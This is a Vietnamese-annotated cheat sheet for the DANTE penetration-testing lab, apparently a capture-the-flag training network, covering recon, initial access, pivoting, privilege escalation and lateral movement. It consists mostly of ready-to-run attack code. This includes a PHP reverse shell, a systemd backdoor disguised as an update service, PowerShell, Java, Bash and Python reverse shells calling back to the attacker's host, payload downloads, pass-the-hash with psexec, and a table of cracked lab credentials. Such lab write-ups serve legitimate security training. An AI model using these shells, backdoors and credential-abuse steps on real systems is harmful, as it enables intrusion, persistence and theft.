# DANTE Lab - Full Cheatsheet

> Tổng hợp toàn bộ lệnh đã dùng trong engagement DANTE  
> Phân loại theo phase rõ ràng

---

## 1. External Reconnaissance

### Nmap
```bash
nmap -sC -sV -oA nmap/external 10.10.110.100
# hoặc full
nmap -p- -sC -sV --min-rate 5000 10.10.110.100
```

### FTP Anonymous
```bash
ftp 10.10.110.100
# login: anonymous / anonymous (hoặc blank)
```

### Tạo wordlist từ web content
```bash
# Lấy content từ web rồi tạo wordlist
cewl http://10.10.110.100 -w wordlist.txt
# hoặc
cat webcontent.txt | tr ' ' '\n' | sort -u > wordlist.txt
```

### PHP Reverse Shell (upload qua FTP / web)
```php
<?php
exec("bash -c 'bash -i >& /dev/tcp/10.10.16.6/4444 0>&1'");
?>
```

**Listener:**
```bash
nc -lvnp 4444
```

---

## 2. Initial Access & Shell Stabilization (DANTE-WEB-NIX01 - 172.16.1.100)

### Stabilize shell
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
# Background: Ctrl+Z
stty raw -echo; fg
export TERM=xterm-256color
stty rows 48 columns 210
```

### Persistence - Systemd Backdoor
```bash
cat > /etc/systemd/system/backdoor.service << EOF
[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart=/bin/bash -c 'while true; do bash -i >& /dev/tcp/10.10.16.7/4444 0>&1; sleep 30; done'
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl enable backdoor.service
systemctl start backdoor.service
```

### Đổi password root (để SSH sau này)
```bash
echo "root:123" | chpasswd
```

---

## 3. Pivoting - Ligolo-ng

### Trên Kali (Proxy)
```bash
sudo ./proxy -selfcert -laddr 0.0.0.0:9999
```

### Trên target Linux (Agent)
```bash
./agent -connect 10.10.16.6:9999 -ignore-cert -retry
```

### Trên target Windows (Agent)
```powershell
Invoke-WebRequest -Uri "http://10.10.16.6:8888/agent.exe" -OutFile "agent.exe"
.\agent.exe -connect 10.10.16.6:9999 -ignore-cert -retry
```

### Tạo TUN interface + route trên Kali
```bash
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
sudo ip route add 172.16.1.0/24 dev ligolo

sudo ip tuntap add user $(whoami) mode tun ligolo1
sudo ip link set ligolo1 up
sudo ip route add 172.16.2.0/24 dev ligolo1
```

---

## 4. Internal Hosts & Credentials

| Host              | IP            | Creds / Notes                          |
|-------------------|---------------|----------------------------------------|
| DANTE-WEB-NIX01   | 172.16.1.100  | Initial foothold                       |
| DANTE-SQL01       | 172.16.1.5    | xp_cmdshell RCE                        |
| DANTE-NIX02       | 172.16.1.10   | margaret:Welcome1!2@3# (restricted)    |
|                   |               | frank:TractorHeadtorchDeskmat          |
| DANTE-WS01        | 172.16.1.13   | gerald (UAC bypass - ConsentPrompt=0)  |
| DANTE-NIX03       | 172.16.1.17   | admin:Password6543                     |
| DANTE-DC01        | 172.16.1.20   | mrb3n:S3kur1ty2020!                    |
| DANTE-WS02        | 172.16.1.101  | dharding (ACE abuse)                   |
| DANTE-WS03        | 172.16.1.102  | SQLi + file upload                     |
| (DC02 related)    | -             | Admin_129834765:SamsungOctober102030   |
|                   |               | ian:VPN123ZXC                          |
| 172.16.2.5        |               | jbercov:myspace7 → Administrator hash  |
| 172.16.2.101      |               | julian:manchesterunited                |
| 172.16.2.6        |               | Sophie creds                           |

---

## 5. Privilege Escalation Techniques

### Restricted Shell Escape (vim)
```bash
# Trong vim
:set shell=/bin/bash
:shell
```

### SUID Shell via Cron/Apache restart (frank)
```python
# apache_restart.py
import os
os.system("cp /bin/sh /tmp/sh; chmod u+s /tmp/sh")
```

### UAC Bypass check (Windows)
```powershell
(Get-ItemProperty HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System).ConsentPromptBehaviorAdmin
# 0 = Elevate without prompting

(Get-ItemProperty HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System).EnableLUA
```

### xp_cmdshell Reverse Shell (SQL01)
```sql
EXEC xp_cmdshell 'powershell -nop -c "$c=New-Object Net.Sockets.TCPClient(''10.10.16.6'',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb+''PS ''+(pwd).Path+''> '';$s.Write(([text.encoding]::ASCII).GetBytes($sb2),0,$sb2.Length)}"'
```

### Java Reverse Shell (một số host)
```java
String host="10.10.16.6";
int port=4444;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s=new Socket(host,port);
InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
OutputStream po=p.getOutputStream(),so=s.getOutputStream();
while(!s.isClosed()){
while(pi.available()>0)so.write(pi.read());
while(pe.available()>0)so.write(pe.read());
while(si.available()>0)po.write(si.read());
so.flush();
po.flush();
Thread.sleep(50);
try{p.exitValue();break;}catch(Exception e){}
};
p.destroy();
s.close();
```

### Hashcat (ben)
```bash
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
# ben:Welcometomyblog
```

---

## 6. Lateral Movement & Post-Exploitation

### Impacket PsExec (Pass-the-Hash)
```bash
impacket-psexec -hashes :4c827b7074e99eefd49d05872185f7f8 dante.admin/Administrator@172.16.2.5
```

### Enable OpenSSH trên Windows
```cmd
sc config sshd start= auto
netsh advfirewall firewall add rule name="OpenSSH Server" dir=in action=allow protocol=TCP localport=22
```

### SQLi + File Upload (WS03)
```bash
sqlmap -r req.txt -p searchdata --dbms=mysql --technique=B --threads=10 --keep-alive --dbs --batch
# Sau đó dùng PoC upload để thả meterpreter
```

### Download file về target
```powershell
powershell -c "Invoke-WebRequest -Uri http://10.10.16.6:8888/shell.exe -OutFile C:\Users\gerald\shell.exe"
```

### pspy (process monitoring)
```bash
./pspy64
```

---

## 7. Flags & Notable Finds

- `DANTE{wHy_y0U_n0_s3cURe?!?!}` (từ 172.16.1.12)

---

## Quick Reference - Reverse Shells

| Type          | One-liner |
|---------------|-----------|
| Bash          | `bash -i >& /dev/tcp/IP/PORT 0>&1` |
| Python        | `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("IP",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'` |
| PowerShell    | (dài - xem phần xp_cmdshell) |
| Java          | (xem phần Java reverse shell) |

---

**Ghi chú:**  
- Luôn dùng Ligolo khi pivot sang 172.16.1.0/24 và 172.16.2.0/24  
- Nhiều host dùng password yếu / re-use  
- UAC tắt hoàn toàn trên một số Windows host → privesc cực dễ
